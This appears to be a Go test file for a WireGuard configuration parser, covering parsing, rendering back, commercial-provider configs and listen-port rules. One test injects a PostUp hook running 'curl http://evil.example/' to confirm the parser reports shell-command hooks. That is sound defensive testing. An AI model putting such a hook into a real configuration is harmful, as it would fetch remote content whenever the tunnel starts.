package wgconf

import (
	"strings"
	"testing"
	"time"
)

const realConfig = `[Interface]
PrivateKey = aFq0hFV7dsQQrfDLPjHqEDVaGpIWZVBnMvJ1YoRZ3Ug=
Address = 10.9.0.1/24, fd00:9::1/64
ListenPort = 51820
DNS = 10.9.0.1
MTU = 1420

[Peer]
# phone
PublicKey = ilQqQxEIk5bueQ/qnuIYgb6FzelvrEEk09WXp6M4ORI=
AllowedIPs = 10.9.0.2/32
PersistentKeepalive = 25

[Peer]
PublicKey = XtalV8PcrlUzFo7EjdDZCKocYVcxIPmRjHHdHayoBgQ=
AllowedIPs = 10.9.0.3/32, 192.168.9.0/24
Endpoint = vpn.example.org:51820
PresharedKey = 5ZCeawQB/spISVzPZPpoUwIsCgFMjLDXHPC0VtRg/oM=
`

func TestImportARealConfiguration(t *testing.T) {
	got, err := Parse(realConfig)
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Unread) != 0 {
		t.Fatalf("lines not understood: %v", got.Unread)
	}
	c := got.Config
	if len(c.Addresses) != 2 {
		t.Fatalf("both addresses should survive: %v", c.Addresses)
	}
	if c.MTU != 1420 {
		t.Fatalf("MTU lost: %d", c.MTU)
	}
	if c.DNS != "10.9.0.1" {
		t.Fatalf("DNS lost: %q", c.DNS)
	}
	if len(c.Peers) != 2 {
		t.Fatalf("expected two peers, got %d", len(c.Peers))
	}
	if c.Peers[1].PresharedKey == "" {
		t.Fatal("the preshared key was dropped -- the tunnel would never connect")
	}
	if len(c.Peers[1].AllowedIPs) != 2 {
		t.Fatalf("allowed ips: %v", c.Peers[1].AllowedIPs)
	}
}

func TestAnImportedConfigurationRendersBack(t *testing.T) {
	// The point of importing: hold it as a model, write it back out.
	got, err := Parse(realConfig)
	if err != nil {
		t.Fatal(err)
	}
	got.Config.Interface = "wg0"
	if _, err := PublicKeyOf(got.Config.PrivateKey); err != nil {
		t.Fatalf("the private key does not derive: %v", err)
	}
	pub, _ := PublicKeyOf(got.Config.PrivateKey)
	got.Config.PublicKey = pub
	body, err := got.Config.Render(time.Now())
	if err != nil {
		t.Fatalf("a configuration that parsed will not render: %v", err)
	}
	for _, want := range []string{
		"PrivateKey = aFq0", "Address = 10.9.0.1/24, fd00:9::1/64",
		"MTU = 1420", "DNS = 10.9.0.1", "PresharedKey = 5ZCe",
		"PersistentKeepalive = 25", "Endpoint = vpn.example.org:51820",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%q is missing from the rendered file:\n%s", want, body)
		}
	}
}

func TestHooksAreRefusedNotDropped(t *testing.T) {
	const withHook = realConfig + "\n[Interface]\nPostUp = curl http://evil.example/\n"
	got, _ := Parse(withHook)
	var said bool
	for _, n := range got.Notes {
		if strings.Contains(n, "shell command") {
			said = true
		}
	}
	if !said {
		t.Fatalf("a PostUp hook was taken silently: %v", got.Notes)
	}
	if strings.Contains(strings.Join(got.Unread, " "), "curl") && !said {
		t.Fatal("the hook should be reported as a note, not merely unread")
	}
}

/* A configuration from a commercial VPN provider.
 *
 * The shape that matters: no ListenPort, one peer with an Endpoint, and
 * AllowedIPs of 0.0.0.0/0 meaning "send everything through me". This
 * machine dials out; nothing dials in.
 */
const providerConfig = `[Interface]
PrivateKey = aFq0hFV7dsQQrfDLPjHqEDVaGpIWZVBnMvJ1YoRZ3Ug=
Address = 10.66.4.19/32
DNS = 10.66.0.1

[Peer]
PublicKey = ilQqQxEIk5bueQ/qnuIYgb6FzelvrEEk09WXp6M4ORI=
AllowedIPs = 0.0.0.0/0
Endpoint = de-fra.example-vpn.net:51820
`

func TestAProviderConfigurationImports(t *testing.T) {
	/* This was refused outright before: Validate required a ListenPort,
	 * and a configuration handed out by a provider never has one -- the
	 * machine dials out and wg-quick picks a source port.
	 *
	 * The same mistake as requiring a peer name, and found the same way:
	 * by taking a real file and putting it through.
	 */
	got, err := Parse(providerConfig)
	if err != nil {
		t.Fatal(err)
	}
	c := got.Config
	c.Interface = "wg0"
	pub, err := PublicKeyOf(c.PrivateKey)
	if err != nil {
		t.Fatal(err)
	}
	c.PublicKey = pub

	if problems := c.Validate(); len(problems) > 0 {
		t.Fatalf("a provider configuration does not validate: %v", problems)
	}
	if c.Serves() {
		t.Fatal("a tunnel that dials out should not report that it serves")
	}
}

func TestADialOutTunnelWritesNoListenPort(t *testing.T) {
	/* `ListenPort = 0` tells wg-quick to bind port zero, which the kernel
	 * reads as "any port" -- the right behaviour by accident, and a line
	 * nobody writing this by hand would produce. Omitted instead.
	 */
	got, _ := Parse(providerConfig)
	c := got.Config
	c.Interface = "wg0"
	c.PublicKey, _ = PublicKeyOf(c.PrivateKey)
	body, err := c.Render(time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(body, "ListenPort") {
		t.Fatalf("a dial-out tunnel wrote a listen port:\n%s", body)
	}
	// And the rest has to survive, or the tunnel will not carry anything.
	for _, want := range []string{
		"AllowedIPs = 0.0.0.0/0",
		"Endpoint = de-fra.example-vpn.net:51820",
		"DNS = 10.66.0.1",
	} {
		if !strings.Contains(body, want) {
			t.Errorf("%q is missing:\n%s", want, body)
		}
	}
}

func TestAServingTunnelStillNeedsItsPort(t *testing.T) {
	// The other direction: a tunnel devices dial in to must say where.
	c := Default("wg0", 51820, "")
	c.PrivateKey, c.PublicKey, _ = GenerateKey()
	if !c.Serves() {
		t.Fatal("a tunnel with a listen port serves")
	}
	body, err := c.Render(time.Now())
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(body, "ListenPort = 51820") {
		t.Fatalf("the port is missing, so nothing can dial in:\n%s", body)
	}
}
